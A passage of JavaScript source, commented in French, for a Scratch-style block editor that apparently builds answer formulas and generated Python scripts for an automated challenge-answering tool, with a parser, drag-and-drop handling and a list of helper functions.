// ══ Blocs ↔ formule texte ↔ script Python : une seule réponse, trois vues ══
// Fonctions du moteur que Python masque par un builtin au sens différent :
// le script généré passe par fx.<nom> (fourni par prog_worker) pour donner
// exactement le même résultat que la formule.
const BLK_PY_FX = new Set(["bin", "bytes", "chr", "hex", "len", "oct", "ord", "range", "reversed", "sorted", "sum"]);

// Lit une expression (syntaxe formule ou Python) et la traduit en arbre de blocs.
// Renvoie { ok, node } ; node = null pour « rien » (None / vide).
function blkParse(src, mode = "formula") {
  const toks = [];
  const re = /\s*(?:(0x[0-9a-fA-F]+|0b[01]+|\d+\.?\d*(?:[eE][+-]?\d+)?|\.\d+(?:[eE][+-]?\d+)?)|("(?:[^"\\]|\\.)*"|'(?:[^'\\]|\\.)*')|([A-Za-z_]\w*)|(\*\*|\/\/|<<|>>|<=|>=|==|!=|[-+*\/%<>&|^~()[\],.]))/y;
  let pos = 0;
  src = String(src ?? "");
  while (pos < src.length) {
    if (/^\s*$/.test(src.slice(pos))) break;
    re.lastIndex = pos;
    const m = re.exec(src);
    if (!m) return { ok: false };
    pos = re.lastIndex;
    if (m[1] !== undefined) toks.push({ k: "num", v: m[1] });
    else if (m[2] !== undefined) toks.push({ k: "str", v: m[2] });
    else if (m[3] !== undefined) toks.push({ k: ["and", "or", "not", "if", "else", "lambda", "for", "in", "is"].includes(m[3]) ? "op" : "name", v: m[3] });
    else toks.push({ k: "op", v: mode === "formula" && m[4] === "^" ? "**" : m[4] });
  }
  let i = 0;
  const peek = (v) => toks[i] && toks[i].k === "op" && toks[i].v === v;
  const eat = (v) => { if (peek(v)) { i++; return true; } return false; };
  const fail = () => { throw new Error("syntaxe"); };
  const unq = (s) => {
    const body = s.slice(1, -1);
    return body.replace(/\\(x[0-9a-fA-F]{2}|u[0-9a-fA-F]{4}|.)/g, (_, c) => {
      if (c[0] === "x" || c[0] === "u") return String.fromCharCode(parseInt(c.slice(1), 16));
      return { n: "\n", t: "\t", r: "\r", "0": "\0" }[c] ?? c;
    });
  };
  const bin = (op, a, b) => (op === "^" ? { t: "fn", fn: "xor", args: [a, b] } : { t: "op", op, a, b });
  const call = (name, args) => {
    if (name === "div" || name === "mul") return args.length === 2 ? { t: "op", op: name === "div" ? "/" : "*", a: args[0], b: args[1] } : fail();
    const d = BLK_FUNC_BY[name];
    if (!d || name.startsWith("__")) return { t: "fn", fn: name, free: true, args };
    if (args.length > d[1].length) return fail();
    return { t: "fn", fn: name, args: d[1].map((_, k) => (k < args.length ? args[k] : null)) };
  };
  const NONE = { t: "none" };
  const atom = () => {
    const t = toks[i++]; if (!t) fail();
    if (t.k === "num") return { t: "num", val: t.v };
    if (t.k === "str") return { t: "str", val: unq(t.v) };
    if (t.k === "name") {
      if (t.v === "None") return NONE;
      if (t.v === "fx" && eat(".")) {
        const n = toks[i++]; if (!n || n.k !== "name" || !peek("(")) fail();
        return { fxName: n.v };
      }
      return peek("(") ? { fxName: t.v } : { t: "var", name: t.v };
    }
    if (t.k === "op" && t.v === "(") { const e = expr(); if (!eat(")")) fail(); return e; }
    return fail();
  };
  const postfix = () => {
    let n = atom();
    for (;;) {
      if (n.fxName !== undefined) {
        if (!eat("(")) fail();
        const args = [];
        if (!eat(")")) { do { args.push(expr()); } while (eat(",")); if (!eat(")")) fail(); }
        n = call(n.fxName, args.map(a => (a === NONE ? null : a)));
      } else if (eat("[")) {
        const idx = expr(); if (!eat("]")) fail();
        n = { t: "fn", fn: "__idx", args: [n === NONE ? null : n, idx === NONE ? null : idx] };
      } else return n;
    }
  };
  const power = () => { const b = postfix(); return eat("**") ? bin("**", b, unary()) : b; };
  const unary = () => {
    if (eat("-")) { const x = unary(); return x.t === "num" ? { t: "num", val: x.val.startsWith("-") ? x.val.slice(1) : "-" + x.val } : { t: "op", op: "-", a: { t: "num", val: "0" }, b: x }; }
    if (eat("+")) return unary();
    if (peek("~") || peek("not")) fail();
    return power();
  };
  const level = (next, ops) => () => {
    let a = next();
    for (;;) { const op = ops.find(o => peek(o)); if (!op) return a; i++; a = bin(op, a, next()); }
  };
  const term = level(unary, ["//", "*", "/", "%"]);
  const arith = level(term, ["+", "-"]);
  const shift = level(arith, ["<<", ">>"]);
  const band = level(shift, ["&"]);
  const bxor = level(band, ["^"]);
  const bor = level(bxor, ["|"]);
  const cmp = () => { const a = bor(); const op = ["==", "!=", "<=", ">=", "<", ">"].find(o => peek(o)); if (!op) return a; i++; return bin(op, a, bor()); };
  const and_ = level(cmp, ["and"]);
  const or_ = level(and_, ["or"]);
  const expr = () => {
    const a = or_();
    if (eat("if")) { const c = or_(); if (!eat("else")) fail(); const b = expr(); return { t: "fn", fn: "__if", args: [c, a, b] }; }
    return a;
  };
  try {
    if (!toks.length) return { ok: true, node: null };
    const n = expr();
    if (i !== toks.length) return { ok: false };
    // NONE -> trou vide (un « None » écrit dans un trou du script généré)
    const clean = (x) => {
      if (!x || x === NONE) return null;
      if (x.t === "op") { x.a = clean(x.a); x.b = clean(x.b); }
      if (x.t === "fn") x.args = x.args.map(clean);
      return x;
    };
    return { ok: true, node: clean(n) };
  } catch { return { ok: false }; }
}

// Arbre -> expression Python (les trous vides deviennent None).
function blkToPy(node) {
  if (!node) return "None";
  if (node.t === "var") return node.name || "None";
  if (node.t === "num") { const v = String(node.val ?? "").trim(); return v !== "" && !isNaN(Number(v)) ? v : "None"; }
  if (node.t === "str") return JSON.stringify(node.val ?? "");
  if (node.t === "op") {
    const a = blkToPy(node.a), b = blkToPy(node.b);
    if (node.op === "/") return `fx.div(${a}, ${b})`;
    return `(${a} ${node.op} ${b})`;
  }
  if (node.t === "fn") {
    const def = BLK_FUNC_BY[node.fn];
    const labels = def ? def[1] : [];
    const args = (node.args || []).slice();
    while (args.length && !args[args.length - 1] && String(labels[args.length - 1] || "").endsWith("?")) args.pop();
    const s = args.map(blkToPy);
    if (node.fn === "__idx") return `${s[0] ?? "None"}[${s[1] ?? "None"}]`;
    if (node.fn === "__if") return `(${s[1] ?? "None"} if ${s[0] ?? "None"} else ${s[2] ?? "None"})`;
    if (node.fn === "xor") return `(${s[0] ?? "None"} ^ ${s[1] ?? "None"})`;
    const name = node.fn || "fonction";
    return `${BLK_PY_FX.has(name) ? "fx." : ""}${name}(${s.join(", ")})`;
  }
  return "None";
}
// Enlève les parenthèses qui entourent toute l'expression (plus lisible).
function blkStripOuter(s) {
  if (!s.startsWith("(") || !s.endsWith(")")) return s;
  let d = 0;
  for (let k = 0; k < s.length; k++) { if (s[k] === "(") d++; else if (s[k] === ")") { d--; if (d === 0 && k < s.length - 1) return s; } }
  return s.slice(1, -1);
}
function blkGenScript(r) {
  const names = [...new Set(r.vars.map(v => v.name).filter(n => /^[A-Za-z_]\w*$/.test(n || "")))];
  const lines = ["def reponse(q, v):"];
  names.forEach(n => lines.push(`    ${n} = num(v[${JSON.stringify(n)}])`));
  lines.push(`    return ${r.blockTree ? blkStripOuter(blkToPy(r.blockTree)) : "None"}`);
  return lines.join("\n") + "\n";
}
// Un script « suivable » : def reponse(q, v): + lignes x = num(v["x"]) + return <expr>.
function blkParseScript(code) {
  const lines = String(code || "").split("\n").map(l => l.replace(/\s+$/, "")).filter(l => l.trim() && !/^\s*#/.test(l));
  if (!lines.length || !/^def\s+(reponse|solve|answer)\s*\(\s*q\s*,\s*v\s*\)\s*:$/.test(lines[0].trim())) return { ok: false };
  const body = lines.slice(1);
  if (!body.length) return { ok: false };
  for (const l of body.slice(0, -1)) {
    if (!/^\s+[A-Za-z_]\w*\s*=\s*(num\()?\s*v\[\s*("[^"]*"|'[^']*')\s*\]\s*\)?\s*$/.test(l)) return { ok: false };
  }
  const m = body[body.length - 1].match(/^\s+return\s+(.*?)\s*(#.*)?$/);
  if (!m) return { ok: false };
  return blkParse(m[1], "python");
}
// Le script est-il le nôtre (généré ou réécrit dans la forme suivable) ?
function blkScriptIsCustom(r) {
  const s = (r.script || "").trim();
  if (!s || s === PWN_SCRIPT_TEMPLATE.trim()) return false;
  return !blkParseScript(r.script).ok;
}
// Après un changement des blocs (ou des variables) : formule + script suivent.
function blkSyncFromTree(r) {
  const comp = compileBlock(r.blockTree);
  if (comp.ok) r.formula = comp.s;
  if (!r.scriptCustom) r.script = blkGenScript(r);
}
// Mise à niveau d'une règle enregistrée avant la synchro.
function blkInitSync(r) {
  if (r._synced) return;
  r._synced = true;
  if (!r.blockTree && (r.formula || "").trim()) { const p = blkParse(r.formula, "formula"); if (p.ok) r.blockTree = p.node; }
  r.scriptCustom = blkScriptIsCustom(r);
  if (!r.scriptCustom) r.script = blkGenScript(r);
}

// Un chemin = [racine, segments...] ; racine "M" = la réponse, "L3" = le 4e bloc
// posé librement sur le plan. Segments : "a"/"b" pour un opérateur, index pour une fonction.
// r.blockLoose = [{ n: nœud, x, y }] (positions en px dans le plan de travail).
function blkLooseNorm(r) {
  // ancien format (nœuds nus, sans position) : on les aligne en haut du plan
  r.blockLoose = (r.blockLoose || []).filter(Boolean).map((e, i) => e.n !== undefined ? e : { n: e, x: 16 + (i % 4) * 150, y: 80 + Math.floor(i / 4) * 54 }).filter(e => e.n);
  if (!r.answerPos) r.answerPos = { x: 16, y: 16 };
}
function blkRoot(r, key) { if (key === "M") return r.blockTree; const e = (r.blockLoose || [])[+String(key).slice(1)]; return e ? e.n : null; }
function blkNodeAt(r, path) {
  let n = blkRoot(r, path[0]);
  for (const seg of path.slice(1)) { if (!n) return null; n = n.t === "op" ? (seg === "a" ? n.a : n.b) : n.t === "fn" ? n.args[+seg] : null; }
  return n;
}
function blkSetAt(r, path, val) {
  if (path.length === 1) {
    if (path[0] === "M") r.blockTree = val;
    else { const e = (r.blockLoose || [])[+String(path[0]).slice(1)]; if (e) e.n = val; }
    return;
  }
  const parent = blkNodeAt(r, path.slice(0, -1)), seg = path[path.length - 1];
  if (!parent) return;
  if (parent.t === "op") { if (seg === "a") parent.a = val; else parent.b = val; }
  else if (parent.t === "fn") parent.args[+seg] = val;
}
// Fabrique un bloc vide à partir d'un choix de la palette.
function blkMake(kind) {
  if (kind.startsWith("var:")) return { t: "var", name: kind.slice(4) };
  if (kind === "num") return { t: "num", val: "" };
  if (kind === "str") return { t: "str", val: "" };
  if (kind.startsWith("op:")) return { t: "op", op: kind.slice(3), a: null, b: null };
  if (kind === "fnfree") return { t: "fn", fn: "", free: true, args: [null] };
  if (kind.startsWith("fn:") || kind.startsWith("fn1:")) {
    const f = kind.slice(kind.indexOf(":") + 1); const d = BLK_FUNC_BY[f];
    return { t: "fn", fn: f, args: (d ? d[1] : [""]).map(() => null) };
  }
  return null;
}
function blkLabel(fn) { const d = BLK_FUNC_BY[fn]; return d ? d[2] : fn; }

// Rendu d'un nœud (ou d'un trou vide) en HTML, avec son chemin encodé.
function renderBlockNode(node, path, slotLabel = "") {
  const p = JSON.stringify(path).replace(/"/g, "&quot;");
  if (!node) {
    const opt = slotLabel.endsWith("?");
    // Trou façon Scratch : on y tape directement un nombre, un texte ou un nom
    // de variable, on y glisse un bloc, ou « + » ouvre la palette.
    const ph = slotLabel ? slotLabel.replace(/\?$/, "") : "";
    return `<span class="blk-slot${opt ? " opt" : ""}" data-path="${p}" title="${opt ? "facultatif : " : ""}tape une valeur, glisse un bloc ici, ou clique +"><input class="blk-slot-in" data-path="${p}" placeholder="${escapeHtml(ph)}" size="${Math.max(2, ph.length)}" spellcheck="false" autocomplete="off" aria-label="${escapeHtml(ph || "valeur")}"><button type="button" class="blk-slot-pick" data-path="${p}" title="choisir un bloc" aria-label="choisir un bloc">+</button></span>`;
  }
  const del = `<button type="button" class="blk-del" data-path="${p}" title="enlever ce bloc" aria-label="enlever">×</button>`;
  const drag = `draggable="true" data-bpath="${p}"`;
  if (node.t === "var") return `<span class="blk blk-var" ${drag}>${escapeHtml(node.name || "?")}${del}</span>`;
  if (node.t === "num") return `<span class="blk blk-num" ${drag}><input class="blk-in" data-path="${p}" inputmode="numeric" value="${escapeHtml(String(node.val ?? ""))}" placeholder="0">${del}</span>`;
  if (node.t === "str") return `<span class="blk blk-str" ${drag}>“<input class="blk-in" data-path="${p}" value="${escapeHtml(String(node.val ?? ""))}" placeholder="texte">”${del}</span>`;
  if (node.t === "op") {
    const sel = `<select class="blk-op-sel" data-path="${p}" title="changer l'opérateur">${BLK_OPS.map(([v, l]) => `<option value="${escapeHtml(v)}"${v === node.op ? " selected" : ""} title="${escapeHtml(l)}">${escapeHtml(v)}</option>`).join("")}</select>`;
    return `<span class="blk blk-op" ${drag}>${renderBlockNode(node.a, path.concat("a"))}${sel}${renderBlockNode(node.b, path.concat("b"))}${del}</span>`;
  }
  if (node.t === "fn") {
    const def = BLK_FUNC_BY[node.fn];
    const labels = def ? def[1] : [];
    const many = (node.args || []).length > 1;
    const inner = (node.args || []).map((c, i) => renderBlockNode(c, path.concat(String(i)), many || node.free ? (labels[i] || `arg ${i + 1}`) : "")).join('<span class="blk-comma">,</span>');
    if (node.fn === "__if" || node.fn === "__idx") {
      const [c0, c1, c2] = (node.args || []).map((c, i) => renderBlockNode(c, path.concat(String(i)), labels[i]));
      const body = node.fn === "__if"
        ? `<span class="blk-fn-name">si</span>${c0}<span class="blk-fn-name">alors</span>${c1}<span class="blk-fn-name">sinon</span>${c2}`
        : `<span class="blk-fn-name">élément</span>${c1}<span class="blk-fn-name">de</span>${c0}`;
      return `<span class="blk blk-fn" ${drag}>${body}${del}</span>`;
    }
    const name = node.free
      ? `<input class="blk-in blk-fname" data-path="${p}" value="${escapeHtml(node.fn || "")}" placeholder="fonction" spellcheck="false" title="nom d'une fonction du moteur (voir « Toutes les fonctions »)">`
      : `<span class="blk-fn-name" title="${escapeHtml(node.fn)}()">${escapeHtml(blkLabel(node.fn))}</span>`;
    const arity = node.free ? `<span class="blk-arity"><button type="button" class="blk-argm" data-path="${p}" title="un trou de moins">−</button><button type="button" class="blk-argp" data-path="${p}" title="un trou de plus">+</button></span>` : "";
    return `<span class="blk blk-fn" ${drag}>${name}<span class="blk-paren">(</span>${inner}<span class="blk-paren">)</span>${arity}${del}</span>`;
  }
  return "";
}

// Palette permanente façon Scratch : onglets de catégories + recherche.
function blkPaletteItems(r) {
  const names = r.vars.map(v => v.name).filter(Boolean);
  const items = names.map(n => ({ kind: "var:" + n, label: n, cls: "blk-var", cat: "base", find: n }));
  items.push({ kind: "num", label: "nombre", cls: "blk-num", cat: "base", find: "nombre number" },
             { kind: "str", label: "texte", cls: "blk-str", cat: "base", find: "texte string" },
             { kind: "fnfree", label: "fonction libre…", cls: "blk-fn", cat: "base", find: "fonction libre autre" });
  BLK_OPS.forEach(([v, l, cat]) => items.push({ kind: "op:" + v, label: `a ${v} b`, cls: "blk-op", cat, find: `${v} ${l}`, title: l }));
  BLK_FUNCS.forEach(([f, args, l, cat]) => items.push({ kind: "fn:" + f, label: l, cls: "blk-fn", cat, find: `${f} ${l}`, title: f.startsWith("__") ? l : `${f}(${args.join(", ")})` }));
  return items;
}
function blkPaletteHTML(r, chipTag = "span") {
  const cur = r.blkCat || "base";
  const tabs = BLK_CATS.map(([k, l]) => `<button type="button" class="blk-cat${k === cur ? " on" : ""}" data-cat="${k}">${escapeHtml(l)}</button>`).join("");
  const chips = blkPaletteItems(r).map(it =>
    `<${chipTag} ${chipTag === "button" ? 'type="button" ' : ""}class="blk-pal-chip ${it.cls}" draggable="true" data-kind="${escapeHtml(it.kind)}" data-cat="${it.cat}" data-find="${escapeHtml(it.find.toLowerCase())}" title="${escapeHtml(it.title || "glisse-le dans un trou ou sur l'établi")}"${it.cat === cur ? "" : " hidden"}>${escapeHtml(it.label)}</${chipTag}>`).join("");
  const noVar = !r.vars.some(v => v.name) ? `<span class="blk-pal-empty" data-cat="base"${cur === "base" ? "" : " hidden"}>${escapeHtml(r._noVarHint || "pas encore de variable : sélectionne un nombre dans le terminal")}</span>` : "";
  return `<div class="blk-pal-top"><div class="blk-cats" role="tablist">${tabs}</div><input type="search" class="blk-search" placeholder="chercher un bloc…" spellcheck="false" aria-label="chercher un bloc"></div>
    <div class="blk-pal-chips">${noVar}${chips}<span class="blk-pal-none" hidden>aucun bloc ne correspond</span></div>`;
}
// Filtre des puces sans re-rendu (garde le focus dans la recherche).
function blkWirePalette(pal, r) {
  const apply = () => {
    const q = pal.querySelector(".blk-search").value.trim().toLowerCase();
    const cur = r.blkCat || "base";
    let shown = 0;
    pal.querySelectorAll(".blk-pal-chip, .blk-pal-empty").forEach(c => {
      const vis = q ? (c.dataset.find || "").includes(q) : c.dataset.cat === cur;
      c.hidden = !vis; if (vis && c.classList.contains("blk-pal-chip")) shown++;
    });
    pal.querySelector(".blk-pal-none").hidden = shown > 0 || !q;
    pal.querySelectorAll(".blk-cat").forEach(b => b.classList.toggle("on", !q && b.dataset.cat === cur));
  };
  pal.querySelectorAll(".blk-cat").forEach(b => b.addEventListener("click", () => { r.blkCat = b.dataset.cat; pal.querySelector(".blk-search").value = ""; apply(); }));
  pal.querySelector(".blk-search").addEventListener("input", apply);
  pal.querySelector(".blk-search").addEventListener("keydown", (e) => { if (e.key === "Escape") { e.target.value = ""; apply(); } });
  return apply;
}

// Remplit l'éditeur de blocs d'une règle et branche ses interactions.
// Plan de travail libre façon Scratch : la réponse et les autres blocs sont
// posés où on les lâche (x/y), on les assemble ensuite en les glissant dans les trous.
let blkDragOff = { dx: 12, dy: 12 };   // où on a attrapé le bloc (pour le reposer au même endroit)
function renderBlockEditor(card, r) {
  const host = card.querySelector(".pr-blocks-editor");
  if (!host) return;
  blkLooseNorm(r);
  blkSyncFromTree(r);
  const comp = compileBlock(r.blockTree);
  const search = host.querySelector(".blk-search")?.value || "";
  const at = (o) => `left:${Math.round(o.x)}px;top:${Math.round(o.y)}px`;
  host.innerHTML = `
    <div class="blk-palette">${blkPaletteHTML(r)}</div>
    <div class="blk-canvas">
      <div class="blk-root blk-answer" draggable="true" style="${at(r.answerPos)}" title="attrape « réponse = » pour déplacer"><span class="blk-answer-t">réponse =</span>${renderBlockNode(r.blockTree, ["M"])}</div>
      ${r.blockLoose.map((e, i) => `<div class="blk-root blk-loose" style="${at(e)}">${renderBlockNode(e.n, ["L" + i])}</div>`).join("")}
      ${r.blockLoose.length ? "" : `<span class="blk-bench-hint">Plan libre : lâche les blocs où tu veux, côte à côte, puis glisse-les dans les trous. Dans un trou, tu peux aussi taper un nombre ou un texte.</span>`}
    </div>
    <div class="blk-foot">
      <span class="blk-eq">réponse envoyée =</span>
      <code class="blk-formula${comp.ok ? "" : " bad"}">${comp.ok ? escapeHtml(comp.s) : "bloc incomplet…"}</code>
      ${r.blockLoose.length ? `<button type="button" class="btn-link blk-clear-bench" title="supprime les blocs posés à côté (pas la réponse)">ranger les blocs en trop</button>` : ""}
    </div>`;
  const pal = host.querySelector(".blk-palette");
  const applyFilter = blkWirePalette(pal, r);
  if (search) { pal.querySelector(".blk-search").value = search; applyFilter(); }
  // r._onChange : éditeur réutilisé ailleurs (Prog > Page web) ; sinon règle socket
  const changed = () => { if (r._onChange) r._onChange(); else { pwnSave(); schedulePwnPreview(); } };
  const refresh = () => { renderBlockEditor(card, r); changed(); };
  const pathOf = (el) => JSON.parse(el.dataset.path);
  const canvas = host.querySelector(".blk-canvas");
  // hauteur du plan : suit les blocs posés le plus bas
  let bottom = 0;
  canvas.querySelectorAll(".blk-root").forEach(el => { bottom = Math.max(bottom, el.offsetTop + el.offsetHeight); });
  canvas.style.height = Math.max(200, bottom + 70) + "px";

  host.querySelectorAll(".blk-slot-pick").forEach(b => b.addEventListener("click", (e) => { e.stopPropagation(); openBlockPalette(e.currentTarget, r, pathOf(e.currentTarget), refresh); }));
  host.querySelectorAll(".blk-slot").forEach(s => s.addEventListener("click", (e) => { if (e.target === s) s.querySelector(".blk-slot-in")?.focus(); }));
  // taper dans un trou : nombre -> bloc nombre, nom de variable -> variable, sinon texte
  host.querySelectorAll(".blk-slot-in").forEach(inp => {
    const commit = () => {
      const v = inp.value.trim(); if (!v) return;
      const names = r.vars.map(x => x.name).filter(Boolean);
      const node = names.includes(v) ? { t: "var", name: v }
        : (!isNaN(Number(v)) ? { t: "num", val: v } : { t: "str", val: inp.value });
      blkSetAt(r, pathOf(inp), node); refresh();
    };
    inp.addEventListener("keydown", (e) => { if (e.key === "Enter") { e.preventDefault(); commit(); } else if (e.key === "Escape") { inp.value = ""; inp.blur(); } });
    inp.addEventListener("change", commit);
  });
  host.querySelectorAll(".blk-del").forEach(b => b.addEventListener("click", (e) => { e.stopPropagation(); blkSetAt(r, pathOf(e.currentTarget), null); refresh(); }));
  host.querySelectorAll(".blk-op-sel").forEach(s => s.addEventListener("change", (e) => { const n = blkNodeAt(r, pathOf(e.currentTarget)); if (n) n.op = e.currentTarget.value; refresh(); }));
  host.querySelectorAll(".blk-argp, .blk-argm").forEach(b => b.addEventListener("click", (e) => {
    const n = blkNodeAt(r, pathOf(e.currentTarget)); if (!n) return;
    if (e.currentTarget.classList.contains("blk-argp")) n.args.push(null); else if (n.args.length) n.args.pop();
    refresh();
  }));
  host.querySelector(".blk-clear-bench")?.addEventListener("click", () => { r.blockLoose = []; refresh(); });
  host.querySelectorAll(".blk-in").forEach(inp => inp.addEventListener("input", (e) => {
    const n = blkNodeAt(r, pathOf(e.currentTarget)); if (!n) return;
    if (e.currentTarget.classList.contains("blk-fname")) n.fn = e.currentTarget.value.trim(); else n.val = e.currentTarget.value;
    blkSyncFromTree(r); const comp2 = compileBlock(r.blockTree);
    const code = host.querySelector(".blk-formula"); if (code) { code.textContent = comp2.ok ? comp2.s : "bloc incomplet…"; code.classList.toggle("bad", !comp2.ok); }
    changed();
  }));
  // ── glisser-déposer façon Scratch ──
  const grab = (e, el) => { const rc = el.getBoundingClientRect(); blkDragOff = { dx: e.clientX - rc.left, dy: e.clientY - rc.top }; };
  host.querySelectorAll(".blk-pal-chip").forEach(c => c.addEventListener("dragstart", (e) => {
    grab(e, c); e.dataTransfer.setData("text/plain", "new:" + c.dataset.kind); e.dataTransfer.effectAllowed = "copyMove";
  }));
  host.querySelectorAll(".blk[data-bpath]").forEach(b => b.addEventListener("dragstart", (e) => {
    if (e.target.closest("input, select, .blk-del, .blk-slot")) { e.preventDefault(); return; }
    e.stopPropagation(); grab(e, b);
    e.dataTransfer.setData("text/plain", "move:" + b.dataset.bpath); e.dataTransfer.effectAllowed = "copyMove";
  }));
  const ans = host.querySelector(".blk-answer");
  ans.addEventListener("dragstart", (e) => {
    if (e.target !== ans && e.target.closest?.(".blk, .blk-slot, input, select, button")) return;  // un bloc intérieur gère son propre glisser
    grab(e, ans); e.dataTransfer.setData("text/plain", "answer"); e.dataTransfer.effectAllowed = "move";
  });
  // Lit ce qui est glissé : un nouveau bloc, ou un bloc retiré de sa place.
  const take = (data, target) => {
    if (data.startsWith("new:")) return blkMake(data.slice(4));
    if (!data.startsWith("move:")) return null;
    const src = JSON.parse(data.slice(5));
    if (target && src.length <= target.length && src.every((s, i) => String(target[i]) === String(s))) return null;  // pas dans lui-même
    const node = blkNodeAt(r, src); if (!node) return null;
    blkSetAt(r, src, null);
    return node;
  };
  host.querySelectorAll(".blk-slot").forEach(t => {
    t.addEventListener("dragover", (e) => { e.preventDefault(); e.stopPropagation(); t.classList.add("drop-over"); });
    t.addEventListener("dragleave", (e) => { if (!t.contains(e.relatedTarget)) t.classList.remove("drop-over"); });
    t.addEventListener("drop", (e) => {
      e.preventDefault(); e.stopPropagation(); t.classList.remove("drop-over");
      const target = pathOf(t);
      const node = take(e.dataTransfer.getData("text/plain") || "", target); if (!node) return;
      blkSetAt(r, target, node); refresh();
    });
  });
  // Ailleurs sur le plan : le bloc reste exactement là où on le lâche.
  canvas.addEventListener("dragover", (e) => { e.preventDefault(); canvas.classList.add("drop-over"); });
  canvas.addEventListener("dragleave", (e) => { if (!canvas.contains(e.relatedTarget)) canvas.classList.remove("drop-over"); });
  canvas.addEventListener("drop", (e) => {
    e.preventDefault(); canvas.classList.remove("drop-over");
    const data = e.dataTransfer.getData("text/plain") || "";
    const rc = canvas.getBoundingClientRect();
    const pos = {
      x: Math.max(0, Math.min(canvas.clientWidth - 48, e.clientX - rc.left + canvas.scrollLeft - blkDragOff.dx)),
      y: Math.max(0, e.clientY - rc.top + canvas.scrollTop - blkDragOff.dy),
    };
    if (data === "answer") { r.answerPos = pos; refresh(); return; }
    const m = data.match(/^move:\[\s*"L(\d+)"\s*\]$/);
    if (m) { const ent = r.blockLoose[+m[1]]; if (ent) { ent.x = pos.x; ent.y = pos.y; } refresh(); return; }
    // réponse vide : un dépôt sur sa ligne la remplit directement
    const onAnswer = !!e.target.closest(".blk-answer") && !r.blockTree;
    const node = take(data, null); if (!node) return;
    if (onAnswer) r.blockTree = node; else r.blockLoose.push({ n: node, x: pos.x, y: pos.y });
    refresh();
  });
}

// Palette flottante (clic sur un trou) : mêmes blocs, avec recherche.
let blkPopEl = null;
function closeBlockPalette() { if (blkPopEl) { blkPopEl.remove(); blkPopEl = null; document.removeEventListener("pointerdown", blkPopOutside, true); } }
function blkPopOutside(e) { if (blkPopEl && !blkPopEl.contains(e.target) && !e.target.closest(".blk-slot-pick")) closeBlockPalette(); }
function openBlockPalette(anchor, r, path, done) {
  closeBlockPalette();
  const pop = document.createElement("div");
  pop.className = "blk-pop blk-palette";
  pop.innerHTML = blkPaletteHTML(r, "button");
  document.body.appendChild(pop);
  blkPopEl = pop;
  blkWirePalette(pop, r);
  const rc = anchor.getBoundingClientRect();
  pop.style.left = Math.max(8, Math.min(rc.left, window.innerWidth - pop.offsetWidth - 12)) + "px";
  pop.style.top = (rc.bottom + pop.offsetHeight + 12 > window.innerHeight ? Math.max(8, rc.top - pop.offsetHeight - 6) : rc.bottom + 6) + "px";
  pop.querySelectorAll(".blk-pal-chip").forEach(b => { b.draggable = false; b.addEventListener("click", () => { blkSetAt(r, path, blkMake(b.dataset.kind)); closeBlockPalette(); done(); }); });
  pop.querySelector(".blk-search").focus();
  setTimeout(() => document.addEventListener("pointerdown", blkPopOutside, true), 0);
}

// ── puces de fonctions (dans la règle active, mode formule) ──
const PWN_CHIPS = [
  ["a*b", "a*b"], ["+", "+"], ["-", "-"], ["//", "//"], ["%", "%"], ["**", "**"],
  ["calc(e)", "calc("], ["op(a,o,b)", "op("], ["sqrt()", "sqrt("], ["isqrt()", "isqrt("], ["abs()", "abs("], ["round()", "round("],
  ["hex()", "hex("], ["bin()", "bin("], ["int(x,16)", "int("], ["tobase(n,b)", "tobase("], ["chr()", "chr("], ["ord()", "ord("],
  ["rev()", "rev("], ["b64()", "b64("], ["unb64()", "unb64("], ["words2num()", "words2num("], ["unroman()", "unroman("],
  ["unmorse()", "unmorse("], ["caesar(s,k)", "caesar("], ["md5()", "md5("], ["sum()", "sum("], ["sorted()", "sorted("],
  ["join(l,' ')", "join("], ["nums()", "nums("], ["factor()", "factor("], ["isprime()", "isprime("], ["gcd()", "gcd("],
  ["pow(x,y,m)", "pow("], ["invmod()", "invmod("], ["fib()", "fib("], ["p64()", "p64("],
];
const pwnChipsEl = document.createElement("div");
pwnChipsEl.className = "pwn-chips";
pwnChipsEl.innerHTML = PWN_CHIPS.map(([label, ins]) =>
  `<button type="button" class="pwn-chip" data-ins="${escapeHtml(ins)}">${escapeHtml(label)}</button>`).join("");
pwnChipsEl.addEventListener("mousedown", (e) => e.preventDefault()); // garde le focus dans la formule
pwnChipsEl.addEventListener("click", (e) => {
  const b = e.target.closest(".pwn-chip");
  const f = $(`.pwn-rule[data-i="${pwn.active}"] .pr-formula`);
  if (!b || !f) return;
  const rule = activeRule();
  let ins = b.dataset.ins;
  if (ins === "a*b") ins = rule.vars.length >= 2 ? `${rule.vars[0].name}*${rule.vars[1].name}` : "*";
  const st = f.selectionStart ?? f.value.length, en = f.selectionEnd ?? f.value.length;
  const inner = f.value.slice(st, en);
  const close = ins.endsWith("(") ? ")" : "";
  f.value = f.value.slice(0, st) + ins + inner + close + f.value.slice(en);
  const pos = st + ins.length + inner.length;
  f.focus(); f.setSelectionRange(pos, pos);
  rule.formula = f.value;
  pwnSave(); schedulePwnPreview();
});
function placePwnChips() {
  const slot = $(`.pwn-rule[data-i="${pwn.active}"] .pr-chips-slot`);
  const r = pwn.rules[pwn.active];
  if (slot && r && r.mode !== "script" && r.useBlocks === false) slot.appendChild(pwnChipsEl);
  else pwnChipsEl.remove();
}

// ── aide : toutes les fonctions ──
const PWN_FUNC_HELP = [
  ["Calcul", "+ - * / // % ** (ou ^), abs round floor ceil trunc, min max sum prod mean median, sqrt isqrt cbrt iroot(x,k), pow(x,y[,m]) invmod(a,m), gcd lcm, factorial comb perm, log log2 log10 exp, sin cos tan…, pi e"],
  ["Question écrite", "calc(\"(3 + 4) × 12 − 7\") évalue une expression lue dans le texte · op(a, o, b) applique l'opérateur lu (+, x, times, fois, mod…) · words2num(\"forty two\" / \"quatre-vingt-dix\") · num2words(42)"],
  ["Nombres", "isprime nextprime prevprime factor(n) (Pollard rho) phi divisors fib(n) crt([r…],[m…]) digits(n) (somme des chiffres) · roman(n) unroman(s)"],
  ["Bases", "hex(n) bin(n) oct(n) tobase(n, b) frombase(s, b) fromhex(s) frombin(s) int(s, 16) zfill(s, n) · tobin8(s) frombin8(bits) texthex(s) unhextext(hex)"],
  ["Texte", "rev upper lower title strip replace(s,a,b) split(s[,sep]) len count(s,sub) lcount · nums(s) floats(s) words(s) → listes · sorted(l[,1]) reversed unique join(l, sep) · l[0], l[-1], s[::-1]"],
  ["Encodages / crypto", "b64 unb64 b32 unb32 b85 unb85 urlenc urldec · morse unmorse · rot13 rot47 caesar(s,k) atbash vigenere(s,clé[,1]) xorstr(s, clé) · md5 sha1 sha256 sha512 crc32"],
